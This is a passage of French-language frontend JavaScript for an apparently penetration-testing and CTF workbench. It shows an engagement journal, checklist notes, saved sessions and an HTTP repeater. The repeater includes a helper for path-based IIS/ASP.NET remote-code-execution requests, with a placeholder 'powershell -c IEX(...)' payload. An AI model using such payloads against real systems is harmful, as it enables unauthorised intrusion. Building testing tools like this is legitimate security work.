        vis ? e.detail : "•".repeat(12));
    } else if (e.kind === "job") {
      detail = h("div", {}, e.detail ? h("div", { class: "muted small" }, e.detail) : null,
        e.command ? h("div", { class: "n-body" }, h("code", {}, e.command), h("button", { class: "ghost small", onclick: () => copy(e.command) }, "Copier")) : null);
    } else if (e.detail) {
      const txt = long && !open ? e.detail.split("\n").slice(0, 8).join("\n") + "\n…" : e.detail;
      detail = h("div", {}, h("pre", { class: "j-detail" }, txt),
        long ? h("button", { class: "ghost small", onclick: () => { open ? J.open.delete(e.id) : J.open.add(e.id); render(); } }, open ? "Réduire" : "Tout voir") : null);
    }
    const job = e.job ? S.jobs.find((j) => j.id === e.job) : null;
    return h("li", { class: `j-item k-${e.kind}${e.status === "failed" ? " failed" : ""}` },
      h("span", { class: "j-time", title: new Date(e.ts * 1000).toLocaleString("fr-FR") }, jWhen(e.ts)),
      h("span", { class: "j-icon", title: label }, icon),
      h("div", { class: "grow" },
        h("div", { class: "j-title" }, h("strong", {}, e.text),
          e.status === "failed" ? h("span", { class: "badge warn" }, "échec") : null,
          e.status === "cancelled" ? h("span", { class: "badge" }, "arrêté") : null,
          e.phase ? h("span", { class: "badge" }, phases[e.phase] || e.phase) : null,
          job ? h("a", { href: "#", class: "small", onclick: (ev) => { ev.preventDefault(); selectJob(job.id); } }, "console") : null),
        detail),
      e.kind === "start" ? null : h("span", { class: "j-actions" },
        h("button", { class: "ghost small", title: "Modifier", onclick: () => { J.edit = e.id; render(); } }, "✎"),
        h("button", { class: "ghost small", title: "Supprimer (double clic)", onclick: () => del(e) }, "✕")));
  };

  const st = S.state;
  const has = (k) => entries.some((e) => e.kind === k);
  const span = entries.length > 1 ? Math.round((entries[0].ts - entries[entries.length - 1].ts) / 60) : 0;
  const summary = h("div", { class: "row left wrap small" },
    h("span", { class: `chip${has("foothold") ? " on" : ""}` }, "🚪 Accès"), h("span", { class: `chip${has("privesc") ? " on" : ""}` }, "👑 Root / admin"),
    h("span", { class: "chip" }, `🏁 ${entries.filter((e) => e.kind === "flag").length} flag(s)`),
    h("span", { class: "muted" }, `${entries.filter((e) => e.kind === "job").length} commande(s) · ${span >= 60 ? `${Math.floor(span / 60)} h ${String(span % 60).padStart(2, "0")}` : `${span} min`} depuis le début · ${st.target}`));

  return h("div", {}, addPanel, exportPanel,
    h("div", { class: "panel" }, h("h3", {}, "Journal de bord"), summary, filters,
      shown.length ? h("ul", { class: "journal" }, shown.slice(0, 400).map(item))
        : h("p", { class: "muted" }, "Rien ici pour l'instant : lance un outil, épingle une ligne de console ou ajoute une note.")));
}

// ── Pense-bête ────────────────────────────────────────────────────────────────
const N = { doc: localStorage.getItem("chocodoc") || "checklist-machine", data: null, relevant: true, q: "", fill: true, open: new Set(), hideDone: false };

function fillVars(text) {
  if (!N.fill) return text;
  const st = S.state;
  const vars = { IP: st.target, DC: st.target, DOMAIN: st.domain || (st.mode === "bounty" ? st.target : ""), URL: st.urls[0] || "", WL: "/usr/share/seclists" };
  let out = text.replace(/\$\{?(IP|DC|DOMAIN|URL|WL)\}?\b/g, (m, k) => vars[k] || m);
  const lh = st.lhost || S.lhost;
  if (lh) out = out.replace(/\bATTACKER_IP\b/g, lh);
  return out;
}

async function checkItem(it, checked) {
  try {
    await api(`/api/workspaces/${S.ws}/docs/${N.doc}/items/${it.id}`, { method: "PUT", body: { checked } });
    it.checked = checked; renderNotes();
  } catch (e) { toast(e.message, true); }
}

function notesBlock() {
  const box = h("div", { id: "notes" }, h("p", { class: "muted" }, "Chargement…"));
  (async () => {
    try {
      if (!S.docs.length) S.docs = await api("/api/docs");
      if (!S.docs.some((d) => d.id === N.doc) && S.docs.length) N.doc = S.docs[0].id;
      N.data = await api(`/api/workspaces/${S.ws}/docs/${N.doc}`);
      renderNotes();
    } catch (e) { box.replaceChildren(h("p", { class: "error" }, e.message)); }
  })();
  return box;
}

const isDone = (it) => it.checked || it.auto_done.length > 0;

function renderNotes() {
  const box = $("#notes"); if (!box || !N.data) return;
  const d = N.data;
  const q = N.q.toLowerCase();
  const all = d.sections.flatMap((s) => s.items);
  const done = all.filter(isDone).length;
  const pct = all.length ? Math.round((100 * done) / all.length) : 0;

  const docSel = h("select", { onchange: (e) => { N.doc = e.target.value; localStorage.setItem("chocodoc", N.doc); render(); } },
    S.docs.map((x) => h("option", { value: x.id, selected: x.id === N.doc }, `${x.title}${x.custom ? " (perso)" : ""}`)));
  const search = h("input", { placeholder: "Chercher (kerberoast, smb, sqli…)", value: N.q, autocomplete: "off" });
  search.oninput = () => { N.q = search.value; clearTimeout(search._t); search._t = setTimeout(() => { renderNotes(); const s = $("#notes .n-search"); if (s) { s.focus(); s.setSelectionRange(s.value.length, s.value.length); } }, 200); };
  search.classList.add("n-search");
  const opt = (key, label) => h("label", { class: "chk" }, h("input", { type: "checkbox", checked: N[key], onchange: (e) => { N[key] = e.target.checked; renderNotes(); } }), label);

  const hiddenSecs = d.sections.filter((s) => !s.relevant).length;
  const head = h("div", { class: "panel" },
    h("div", { class: "row left wrap" }, docSel, h("div", { class: "grow" }), search),
    h("div", { class: "progress" }, h("div", { style: `width:${pct}%` })),
    h("div", { class: "row left wrap small" }, h("strong", {}, `${done}/${all.length} cases (${pct} %)`),
      opt("relevant", `Seulement les sections utiles${hiddenSecs ? ` (${hiddenSecs} masquées)` : ""}`),
      opt("hideDone", "Masquer ce qui est fait"), opt("fill", "Remplir $IP, $DOMAIN, $URL…"),
      h("button", { class: "ghost small", onclick: () => { const anyOpen = N.open.size > 0; N.open = anyOpen ? new Set() : new Set(d.sections.map((s) => s.id)); renderNotes(); } }, "Tout ouvrir / fermer")));

  const secs = d.sections.filter((s) => s.items.length && (!N.relevant || s.relevant || q)).map((s) => {
    let items = s.items;
    if (q) items = items.filter((it) => `${s.title} ${s.parent} ${it.label} ${it.note} ${it.body}`.toLowerCase().includes(q));
    if (N.hideDone) items = items.filter((it) => !isDone(it));
    if (!items.length) return null;
    const sdone = s.items.filter(isDone).length;
    const open = q || N.open.has(s.id);
    const tags = [s.ports.length ? s.ports.join(",") : null, s.web ? "web" : null].filter(Boolean).join(" · ");
    return h("div", { class: `n-sec${sdone === s.items.length ? " complete" : ""}${s.level === 3 ? " sub" : ""}` },
      h("div", { class: "n-head", onclick: () => { N.open.has(s.id) ? N.open.delete(s.id) : N.open.add(s.id); renderNotes(); } },
        h("span", { class: "caret" }, open ? "▾" : "▸"),
        h("strong", { class: "grow" }, s.parent ? h("span", { class: "muted" }, `${s.parent} › `) : null, s.title),
        tags ? h("span", { class: "badge" }, tags) : null,
        h("span", { class: "n-count" }, `${sdone}/${s.items.length}`)),
      open && s.text ? h("p", { class: "n-text" }, s.text) : null,
      open ? h("ul", { class: "n-items" }, items.map((it) => {
        const body = fillVars(it.body);
        return h("li", { class: isDone(it) ? "done" : "" },
          h("input", { type: "checkbox", checked: isDone(it), title: it.auto_done.length && !it.checked ? "Fait par ChocoScan" : "",
            onchange: (e) => checkItem(it, e.target.checked) }),
          h("div", { class: "grow" },
            h("div", {}, it.label, it.auto_done.length ? h("span", { class: "badge auto", title: "Outil déjà lancé depuis ChocoScan" }, `fait par ChocoScan (${it.auto_done.join(", ")})`) : null),
            it.note ? h("div", { class: "n-note" }, fillVars(it.note)) : null,
            body ? h("div", { class: "n-body" }, h("code", {}, body), h("button", { class: "ghost small", onclick: () => copy(body) }, "Copier")) : null));
      })) : null);
  }).filter(Boolean);

  box.replaceChildren(head, ...(secs.length ? secs : [h("p", { class: "muted" }, q ? "Aucune case ne correspond." : "Tout est fait ici 🎉")]),
    h("p", { class: "muted small" }, "Ajoute tes propres pense-bêtes en Markdown dans ~/.chocoscan/docs/ (même format : ## section, - [ ] titre :: commande)."));
}

// ── Sessions sauvegardées ─────────────────────────────────────────────────────
// Le workspace s'enregistre en continu ; une sauvegarde est un point de reprise daté
// (avant un essai risqué, en fin de soirée, pour passer la cible sur un autre PC).
const SESS = { all: false, armed: null };

function armOnce(key, msg) {
  // Double-clic de sécurité sans boîte de dialogue (comme pour les identifiants)
  if (SESS.armed === key) { SESS.armed = null; return true; }
  SESS.armed = key; toast(msg);
  setTimeout(() => { if (SESS.armed === key) SESS.armed = null; }, 3000);
  return false;
}

async function sessionsDialog() {
  const dlg = $("#dlg-sessions");
  if (!dlg.open) dlg.showModal();
  await drawSessions();
}

async function quickSave(label = "") {
  try {
    const r = await api(`/api/workspaces/${S.ws}/sauvegardes`, { method: "POST", body: { label } });
    toast(`Session sauvegardée : ${r.label || new Date(r.ts * 1000).toLocaleString()}`);
    return r;
  } catch (e) { toast(e.message, true); }
}

async function downloadZip(path, filename) {
  try {
    const res = await fetch(path, { headers: { "X-Token": TOKEN } });
    if (!res.ok) throw new Error((await res.json().catch(() => ({}))).detail || res.statusText);
    triggerBlobDownload(await res.blob(), filename);
  } catch (e) { toast(e.message, true); }
}

async function drawSessions() {
  const body = $("#sess-body");
  const hasWs = !!S.ws && !$("#app").hidden;
  const all = SESS.all || !hasWs;
  let items;
  try { items = await api(all ? "/api/sauvegardes" : `/api/workspaces/${S.ws}/sauvegardes`); }
  catch (e) { body.replaceChildren(h("p", { class: "error" }, e.message)); return; }

  const label = h("input", { placeholder: "Nom (facultatif) : avant le privesc, fin de soirée…", maxlength: 120, class: "grow" });
  const saveForm = hasWs ? h("form", { class: "row left", onsubmit: async (e) => {
      e.preventDefault(); if (await quickSave(label.value.trim())) drawSessions(); } },
    label, h("button", { type: "submit" }, `💾 Sauvegarder « ${S.ws} » maintenant`)) : null;

  const scopeSel = hasWs ? h("div", { class: "seg" },
    h("button", { class: "small" + (all ? " ghost" : ""), onclick: () => { SESS.all = false; drawSessions(); } }, "Cette cible"),
    h("button", { class: "small" + (all ? "" : " ghost"), onclick: () => { SESS.all = true; drawSessions(); } }, "Toutes les cibles")) : null;

  const file = h("input", { type: "file", accept: ".zip,application/zip" });
  const impName = h("input", { placeholder: "Nom de la cible (facultatif)", pattern: "[A-Za-z0-9_.\\-]+" });
  const importForm = h("form", { class: "row left", onsubmit: async (e) => {
      e.preventDefault();
      const f = file.files[0];
      if (!f) return toast("Choisis le .zip d'une sauvegarde", true);
      try {
        const r = await api(`/api/sauvegardes/import?name=${encodeURIComponent(impName.value.trim())}`,
          { method: "POST", body: f, headers: { "Content-Type": "application/zip" } });
        toast(`Session importée dans la cible ${r.name}`);
        $("#dlg-sessions").close(); S.phase = "dashboard"; await loadWorkspaces(r.name);
      } catch (err) { toast(err.message, true); }
    } }, file, impName, h("button", { type: "submit", class: "ghost" }, "📥 Importer"));

  body.replaceChildren(...[
    h("p", { class: "muted small" }, "Ta cible s'enregistre déjà toute seule. Une sauvegarde garde en plus un point de reprise complet ",
      "(scope, services, résultats, identifiants, notes, journal, jobs et leurs sorties) : pour revenir en arrière, dupliquer la cible ou la reprendre sur un autre PC. ",
      "Pour un simple compte rendu, l'export Markdown suffit."),
    saveForm,
    h("div", { class: "row left" }, h("h4", { style: "margin:.8rem 0 0" }, `Historique (${items.length})`), scopeSel),
    items.length ? h("ul", { class: "sess-list" }, items.map((it) => sessItem(it, all)))
      : h("p", { class: "muted" }, all ? "Aucune sauvegarde pour l'instant." : "Aucune sauvegarde de cette cible pour l'instant."),
    h("h4", { style: "margin:1rem 0 .3rem" }, "Reprendre une sauvegarde d'un autre PC"),
    importForm,
  ].filter(Boolean));
}

function sessItem(it, all) {
  const c = it.counts || {};
  const stats = [c.services ? `${c.services} service(s)` : null, c.findings ? `${c.findings} résultat(s)` : null,
    c.creds ? `${c.creds} identifiant(s)` : null, c.users ? `${c.users} utilisateur(s)` : null,
    c.jobs ? `${c.jobs} job(s)` : null, c.flags ? `🏁 ${c.flags} flag(s)` : null].filter(Boolean).join(" · ") || "cible vide";
  const base = `/api/workspaces/${encodeURIComponent(it.workspace)}/sauvegardes/${it.id}`;
  const into = h("input", { placeholder: "nouvelle cible", pattern: "[A-Za-z0-9_.\\-]+", value: `${it.workspace}-copie` });
  const restore = async (target) => {
    try {
      const r = await api(`${base}/restaurer`, { method: "POST", body: { into: target } });
      toast(target ? `Copie créée : ${r.name}` : `Session restaurée${r.backup ? " (l'état d'avant est dans l'historique)" : ""}`);
      $("#dlg-sessions").close(); S.phase = "dashboard"; await loadWorkspaces(r.name);
    } catch (e) { toast(e.message, true); }
  };
  return h("li", { class: "sess-item" + (it.auto ? " auto" : "") },
    h("div", { class: "sess-main" },
      h("div", {}, h("strong", {}, it.label || "Sans nom"), it.auto ? h("span", { class: "badge", style: "margin-left:.4rem" }, "auto") : null,
        all ? h("span", { class: "badge mine", style: "margin-left:.4rem" }, it.workspace) : null),
      h("span", { class: "muted small" }, `${new Date(it.ts * 1000).toLocaleString()} · ${it.target}${it.domain ? ` (${it.domain})` : ""} · ${fmtSize(it.size || 0)}`),
      h("span", { class: "muted small" }, stats)),
    h("div", { class: "sess-actions" },
      h("button", { class: "small", title: `Remplace la cible ${it.workspace} par cette sauvegarde (son état actuel est sauvegardé avant)`,
        onclick: () => armOnce(`r${it.id}`, `Clique encore sur « Restaurer » : ${it.workspace} reviendra à cette sauvegarde (l'état actuel est gardé dans l'historique)`) && restore("") }, "↺ Restaurer"),
      into,
      h("button", { class: "ghost small", title: "Crée une nouvelle cible à partir de cette sauvegarde, sans toucher à l'originale",
        onclick: () => into.value.trim() ? restore(into.value.trim()) : toast("Donne un nom à la nouvelle cible", true) }, "⧉ Copier"),
      h("button", { class: "ghost small", title: "Télécharger le .zip (pour reprendre sur un autre PC)",
        onclick: () => downloadZip(`${base}.zip`, `chocoscan-${it.workspace}-${it.id}.zip`) }, "⬇ .zip"),
      h("button", { class: "ghost small", title: "Supprimer cette sauvegarde",
        onclick: async () => {
          if (!armOnce(`d${it.id}`, "Clique encore sur 🗑 pour supprimer cette sauvegarde")) return;
          try { await api(base, { method: "DELETE" }); drawSessions(); } catch (e) { toast(e.message, true); }
        } }, "🗑")));
}

// ── Repeater HTTP : une requête à la main, dans le scope ─────────────────────
// La requête en cours d'édition survit à la fermeture de la fenêtre (par cible).
const REP = { ws: null, cur: null, items: [], sel: null };

function repDefault() {
  const st = S.state;
  const host = st.domain || st.target;
  return { method: "GET", url: `http://${host}/`, headers: "", body: "", follow: false, insecure: true, raw: false };
}

// Chemin brut d'une URL (tel quel, sans normaliser) : après l'authority.
function urlPath(u) {
  const m = /^https?:\/\/[^/?#]+(.*)$/i.exec((u || "").trim());
  const t = m ? m[1] : "";
  return t.startsWith("/") ? t : "/" + t;
}

// Une requête en commande curl (pour la garder ailleurs, ou la lancer à la main)
function repCurl(q) {
  const sq = (x) => "'" + String(x).replace(/'/g, "'\\''") + "'";
  const parts = ["curl", "-i", "-s"];
  if (q.insecure) parts.push("-k");
  if (q.raw) parts.push("--path-as-is");   // mode brut : ne pas normaliser le chemin
  if (q.follow && !q.raw) parts.push("-L");
  if (q.method !== "GET") parts.push("-X", q.method);
  for (const l of q.headers.split("\n").map((x) => x.trim()).filter(Boolean)) parts.push("-H", sq(l));
  if (S.state.header) parts.push("-H", sq(S.state.header));
  if (q.body) parts.push("--data-binary", sq(q.body));
  parts.push(sq(q.url));
  return parts.join(" ");
}

async function repeaterDialog(prefill = null) {
  if (!S.ws) return;
  if (REP.ws !== S.ws) Object.assign(REP, { ws: S.ws, cur: null, sel: null });
  if (prefill) REP.cur = { ...repDefault(), ...prefill };
  REP.cur = REP.cur || repDefault();
  const q = REP.cur;

  const method = h("input", { class: "rep-method mono", list: "rep-methods", value: q.method, spellcheck: "false" });
  const methods = h("datalist", { id: "rep-methods" }, ["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"].map((x) => h("option", { value: x })));
  const url = h("input", { class: "rep-urlin mono", value: q.url, spellcheck: "false", placeholder: "http://box.htb/api/users?id=1" });
  const headers = h("textarea", { rows: 7, spellcheck: "false", placeholder: "Cookie: session=…\nAuthorization: Bearer …\nContent-Type: application/json" });
  headers.value = q.headers;
  const body = h("textarea", { rows: 8, spellcheck: "false", placeholder: "Corps de la requête (POST, PUT…)" });
  body.value = q.body;
  const follow = h("input", { type: "checkbox", checked: q.follow });
  const insecure = h("input", { type: "checkbox", checked: q.insecure });
  const rawck = h("input", { type: "checkbox", checked: q.raw });
  const sendBtn = h("button", { title: "Ctrl+Entrée" }, "Envoyer ▶");
  const resp = h("div", { class: "rep-pane" });
  const hist = h("div", { class: "rep-hist" });

  const read = () => (REP.cur = { method: method.value.trim().toUpperCase() || "GET", url: url.value.trim(),
    headers: headers.value, body: body.value, follow: follow.checked, insecure: insecure.checked, raw: rawck.checked });
  [method, url, headers, body].forEach((el) => el.addEventListener("input", read));
  [follow, insecure, rawck].forEach((el) => el.addEventListener("change", read));
  // En mode brut, les redirections ne sont jamais suivies : on grise la case.
  const syncRaw = () => { follow.disabled = rawck.checked; };
  rawck.addEventListener("change", syncRaw);
  syncRaw();
  const fill = (r) => {
    method.value = r.method; url.value = r.url; headers.value = r.headers || ""; body.value = r.body || "";
    if (r.follow != null) follow.checked = r.follow;
    if (r.insecure != null) insecure.checked = r.insecure;
    if (r.raw != null || "follow" in r) rawck.checked = Boolean(r.raw);
    syncRaw(); read();
  };

  const showResponse = (e) => {
    if (!e) { resp.replaceChildren(h("p", { class: "muted" }, "Envoie une requête : la réponse s'affiche ici.")); return; }
    const r = e.response;
    let pretty = false;
    const out = h("pre", { class: "rep-out" });
    const isJson = !r.binary && /json/i.test((r.headers.find(([k]) => k.toLowerCase() === "content-type") || ["", ""])[1]);
    const flt = h("input", { placeholder: "Chercher dans la réponse…", class: "grow" });
    const count = h("span", { class: "muted small" });
    const draw = () => {
      const head = [`HTTP ${r.status} ${r.reason || ""}`.trim(), ...r.headers.map(([k, v]) => `${k}: ${v}`)].join("\n");
      let b = r.binary ? `(binaire, ${r.size} octets, en base64)\n${r.body}` : r.body;
      if (pretty && isJson) { try { b = JSON.stringify(JSON.parse(r.body), null, 2); } catch { /* laissé tel quel */ } }
      const text = r.error ? `Pas de réponse : ${r.error}` : `${head}\n\n${b}`;
      const term = flt.value;
      out.replaceChildren();
      if (!term) { out.textContent = text; count.textContent = ""; return; }
      let i = 0, n = 0, low = text.toLowerCase(), t = term.toLowerCase();
      for (let j = low.indexOf(t); j >= 0 && n < 2000; j = low.indexOf(t, j + t.length)) {
        out.append(text.slice(i, j), h("mark", {}, text.slice(j, j + t.length))); i = j + t.length; n++;
      }
      out.append(text.slice(i));
      count.textContent = `${n} occurrence(s)`;
      const first = out.querySelector("mark"); if (first) first.scrollIntoView({ block: "nearest" });
    };
    flt.oninput = draw;
    const pin = async (kind) => {
      const text = prompt("Titre de l'entrée du journal", `Repeater : ${e.request.method} ${e.request.url} → ${r.status || "erreur"}`);
      if (text === null) return;
      try { await api(`/api/workspaces/${S.ws}/repeater/${e.id}/pin`, { method: "POST", body: { kind, text } });
        toast("Ajouté au journal de bord (avec la requête et la réponse)"); await refreshState(); }
      catch (err) { toast(err.message, true); }
    };
    resp.replaceChildren(...[
      h("div", { class: "rep-line" },
        h("span", { class: `rep-status ${r.status ? "st-" + String(r.status)[0] : "st-5"}` }, r.error ? "Erreur" : `${r.status} ${r.reason || ""}`),
        h("span", { class: "muted small" }, `${r.size} octets · ${r.elapsed_ms} ms`
          + (r.raw ? " · brut" : "") + (r.truncated ? " · tronquée" : "") + (r.note ? ` · ${r.note}` : "")
          + (r.final_url && r.final_url !== e.request.url ? ` · arrivée sur ${r.final_url}` : ""))),
      r.request_line ? h("div", { class: "muted small mono", title: "Ligne de requête envoyée telle quelle (sans réencodage)" }, `▶ ${r.request_line}`) : null,
      ...(r.warnings || []).map((w) => h("div", { class: "rep-warn small" }, `⚠ ${w}`)),
      h("div", { class: "rep-line" }, flt, count,
        isJson ? h("button", { class: "ghost small", onclick: (ev) => { pretty = !pretty; ev.target.textContent = pretty ? "Brut" : "JSON lisible"; draw(); } }, "JSON lisible") : null,
        h("button", { class: "ghost small", onclick: () => copyText(r.body, "Corps copié") }, "Copier le corps")),
      out,
      h("div", { class: "rep-line" },
        h("button", { class: "ghost small", onclick: () => pin("pin"), title: "Garder la requête et la réponse dans le journal (et le writeup)" }, "📌 Épingler au journal"),
        h("button", { class: "ghost small", onclick: () => linkProof({ repeater: e.id }, e.request.url), title: "Noter une vulnérabilité ou compléter un résultat, avec cette requête et sa réponse comme preuve" }, "🔗 Lier à un résultat")),
    ].filter(Boolean));
    draw();
  };

  const loadHistory = async () => {
    try { REP.items = (await api(`/api/workspaces/${S.ws}/repeater`)).items; } catch (err) { toast(err.message, true); REP.items = []; }
    drawHistory();
  };
  const open = async (id) => {
    try {
      const e = await api(`/api/workspaces/${S.ws}/repeater/${id}`);
      REP.sel = id; fill(e.request); showResponse(e); drawHistory();
    } catch (err) { toast(err.message, true); }
  };
  const drawHistory = () => {
    const list = h("ul", {}, REP.items.map((x) => h("li", { class: x.id === REP.sel ? "active" : "", onclick: () => open(x.id),
      title: new Date(x.ts * 1000).toLocaleString("fr-FR") },
      h("span", {}, h("strong", {}, x.method), " ",
        h("span", { class: x.status ? `st-${String(x.status)[0]}` : "st-5" }, x.status || "✗"),
        h("span", { class: "muted" }, ` ${x.size} o`)),
      h("span", { class: "rep-url mono" }, x.url.replace(/^https?:\/\//, "")),
      x.note ? h("span", { class: "rep-note small" }, `✎ ${x.note}`) : null)));
    const clear = async () => {
      if (!REP.items.length || !confirm(`Effacer tout l'historique du Repeater (${REP.items.length} requête(s)) ?`)) return;
      try { await api(`/api/workspaces/${S.ws}/repeater`, { method: "DELETE" }); REP.sel = null; await loadHistory(); }
      catch (err) { toast(err.message, true); }
    };
    const sel = REP.items.find((x) => x.id === REP.sel);
    hist.replaceChildren(
      h("div", { class: "rep-line", style: "padding:.4rem" }, h("strong", { class: "grow" }, `Historique (${REP.items.length})`),
        sel ? h("button", { class: "ghost small", title: "Annoter la requête sélectionnée", onclick: async () => {
          const note = prompt("Note sur cette requête", sel.note || ""); if (note === null) return;
          try { await api(`/api/workspaces/${S.ws}/repeater/${sel.id}`, { method: "PATCH", body: { note } }); await loadHistory(); }
          catch (err) { toast(err.message, true); } } }, "✎") : null,
        sel ? h("button", { class: "ghost small", title: "Retirer la requête sélectionnée", onclick: async () => {
          try { await api(`/api/workspaces/${S.ws}/repeater/${sel.id}`, { method: "DELETE" }); REP.sel = null; await loadHistory(); }
          catch (err) { toast(err.message, true); } } }, "🗑") : null,
        REP.items.length ? h("button", { class: "ghost small", onclick: clear, title: "Tout effacer" }, "Vider") : null),
      REP.items.length ? list : h("p", { class: "muted small", style: "padding:.5rem" }, "Chaque envoi est gardé ici : clique pour le recharger, le modifier et le renvoyer."));
  };

  const send = async () => {
    read();
    sendBtn.disabled = true; sendBtn.textContent = "Envoi…";
    try {
      const e = await api(`/api/workspaces/${S.ws}/repeater/send`, { method: "POST", body: REP.cur });
      REP.sel = e.id; showResponse(e); await loadHistory();
    } catch (err) { toast(err.message, true); }
    finally { sendBtn.disabled = false; sendBtn.textContent = "Envoyer ▶"; }
  };
  sendBtn.onclick = send;
  const openInline = (box) => {
    reqPane.querySelectorAll(".rep-inline").forEach((el) => el.remove());
    reqPane.prepend(box);
  };
  const raw = async () => {
    const ta = h("textarea", { rows: 12, spellcheck: "false", placeholder: "GET /api/users?id=1 HTTP/1.1\nHost: box.htb\nCookie: session=…\n\n(corps éventuel)" });
    const scheme = h("select", {}, h("option", { value: "" }, "http ou https : deviné"), h("option", { value: "https" }, "https"), h("option", { value: "http" }, "http"));
    const box = h("div", { class: "panel rep-inline" }, h("p", { class: "muted small" }, "Colle une requête brute (Burp : clic droit > Copy request ; navigateur : onglet Réseau > Copier les en-têtes de la requête)."),
      ta, h("div", { class: "rep-line" }, scheme, h("button", { class: "small", onclick: async () => {
        try { fill(await api(`/api/workspaces/${S.ws}/repeater/parse`, { method: "POST", body: { raw: ta.value, scheme: scheme.value } }));
          box.remove(); toast("Requête chargée : vérifie-la puis Envoyer"); }
        catch (err) { toast(err.message, true); } } }, "Charger"),
        h("button", { class: "ghost small", onclick: () => box.remove() }, "Annuler")));
    openInline(box); ta.focus();
  };
  const execHeader = async () => {
    read();
    const hdr = h("input", { class: "mono", value: "X-C", spellcheck: "false", placeholder: "X-C" });
    const trig = h("input", { class: "mono grow", value: urlPath(REP.cur.url), spellcheck: "false", placeholder: "/trigger.aspx" });
    const pl = h("textarea", { rows: 4, spellcheck: "false", placeholder: "powershell -c IEX(...)  — lu côté cible via Request.Headers(\"X-C\")" });
    const box = h("div", { class: "panel rep-inline" },
      h("p", { class: "muted small" }, "Déclencheur court dans le chemin, charge utile longue dans un en-tête. Utile quand « / », « [ », « ] », « + » cassent l'injection dans le chemin (RCE path-based IIS/ASP.NET). Charge la requête en mode brut : vérifie-la puis Envoyer."),
      h("div", { class: "rep-line" }, h("label", {}, "En-tête", hdr), h("label", { class: "grow" }, "Chemin (déclencheur)", trig)),
      h("label", {}, "Charge utile (une ligne)", pl),
      h("div", { class: "rep-line" }, h("button", { class: "small", onclick: async () => {
        try {
          fill(await api(`/api/workspaces/${S.ws}/repeater/exec-via-header`, { method: "POST",
            body: { url: REP.cur.url, header: hdr.value.trim(), payload: pl.value, method: REP.cur.method, path: trig.value.trim() } }));
          box.remove(); toast("Requête « exec via en-tête » chargée (mode brut) : vérifie-la puis Envoyer");
        } catch (err) { toast(err.message, true); } } }, "Charger"),
        h("button", { class: "ghost small", onclick: () => box.remove() }, "Annuler")));
    openInline(box); pl.focus();
  };
  const reqPane = h("div", { class: "rep-pane" },
    h("div", { class: "rep-line" }, method, methods, url),
    h("label", {}, "En-têtes (un par ligne : « Nom: valeur »)", headers),
    h("label", {}, "Corps", body),
    h("div", { class: "rep-line" },
      h("label", { class: "chk" }, follow, " Suivre les redirections (dans le scope)"),
      h("label", { class: "chk" }, insecure, " Ignorer le certificat"),
      h("label", { class: "chk", title: "Envoi par socket brute : le chemin part octet pour octet (backslashes, « ? » multiples, segments « ... », U+2028…). Pour les exploits path-based IIS/ASP.NET." }, rawck, " Envoi brut (sans réencodage)")),
    h("div", { class: "rep-line" }, sendBtn,
      h("button", { class: "ghost small", onclick: raw }, "Coller une requête brute"),
      h("button", { class: "ghost small", onclick: execHeader, title: "Préparer une requête RAW avec un déclencheur court dans le chemin et la charge utile longue dans un en-tête (RCE path-based IIS/ASP.NET)" }, "Exec via en-tête"),
      h("button", { class: "ghost small", onclick: () => { const p = repeaterBatchBox(read, fill); openInline(p.box); p.focusEl.focus(); }, title: "Série bornée de variations §FUZZ§ dans le scope (200 max)" }, "§FUZZ§ (Intruder)"),
      h("button", { class: "ghost small", onclick: () => { const q = read(); codecDialog(findJwt(q), q); } }, "🧪 Décodeur"),
      h("button", { class: "ghost small", onclick: () => { const q = read(); const t = S.reg.tools.find((x) => x.id === "sqlmap"); if (!t) return toast("Outil « sqlmap » introuvable", true); $("#dlg-repeater").close(); runDialog(t, { url: q.url }); } }, "SQLMap"),
      h("button", { class: "ghost small", onclick: () => copyText(repCurl(read()), "Commande curl copiée") }, "Copier en curl"),
      h("button", { class: "ghost small", onclick: () => { REP.sel = null; fill(repDefault()); showResponse(null); drawHistory(); } }, "Nouvelle")),
    h("p", { class: "muted small" }, `Scope : ${S.state.scope.join(", ")}${S.state.exclude && S.state.exclude.length ? ` (exclus : ${S.state.exclude.join(", ")})` : ""}. `
      + "Toute requête hors scope (URL ou en-tête Host) est refusée avant de partir."
      + (S.state.header ? ` L'en-tête du programme (${S.state.header.split(":")[0]}) est ajouté à chaque envoi.` : "")));
  [method, url, headers, body].forEach((el) => el.addEventListener("keydown", (ev) => {
    if (ev.key === "Enter" && (ev.ctrlKey || ev.metaKey)) { ev.preventDefault(); send(); }
  }));
  $("#rep-body").replaceChildren(h("div", { class: "rep" }, hist, reqPane, resp));
  showResponse(null);
  drawHistory();
  if (!$("#dlg-repeater").open) $("#dlg-repeater").showModal();
  await loadHistory();
  if (REP.sel && !prefill) open(REP.sel);
}

function setupTerminalControls() {
  const keys = { tab: "\t", ctrlc: "\x03", ctrld: "\x04", ctrlz: "\x1a", clear: "\x0c" };
  document.querySelectorAll("#pty-bar [data-pty-key]").forEach((btn) => {
    btn.onclick = () => {
      const seq = keys[btn.dataset.ptyKey];
      if (seq) sendStdin(seq);
      ($("#pty-direct") && $("#pty-direct").checked ? $("#console") : $("#stdin")).focus();
    };
  });
  if ($("#pty-direct")) {
    $("#pty-direct").onchange = (ev) => {
      const on = ev.target.checked;
      $("#console").classList.toggle("pty-direct", on);
      if (on) $("#console").focus();
    };
  }
  $("#console").addEventListener("keydown", (ev) => {
    if (!$("#pty-direct") || !$("#pty-direct").checked || !S.job || $("#stdin-form").hidden) return;
    if (ev.ctrlKey && !ev.altKey && !ev.metaKey) {
      const k = ev.key.toLowerCase();
      if (k === "c") { ev.preventDefault(); sendStdin("\x03"); return; }
      if (k === "d") { ev.preventDefault(); sendStdin("\x04"); return; }
      if (k === "z") { ev.preventDefault(); sendStdin("\x1a"); return; }
      if (k === "l") { ev.preventDefault(); sendStdin("\x0c"); return; }
      return;
    }
    if (ev.metaKey || ev.altKey) return;
    const job = S.jobs.find((j) => j.id === S.job);
    const enter = job && job.pty ? "\r" : "\n";
    const map = { Enter: enter, Backspace: "\x7f", Tab: "\t", ArrowUp: "\x1b[A", ArrowDown: "\x1b[B", ArrowRight: "\x1b[C", ArrowLeft: "\x1b[D", Escape: "\x1b" };
    if (map[ev.key]) { ev.preventDefault(); sendStdin(map[ev.key]); }
    else if (ev.key.length === 1) { ev.preventDefault(); sendStdin(ev.key); }
  });
  $("#stdin").addEventListener("keydown", (ev) => {
    if (!S.job || (ev.key !== "ArrowUp" && ev.key !== "ArrowDown")) return;
    const st = STDIN_HIST[S.job];
    if (!st || !st.items.length) return;
    ev.preventDefault();
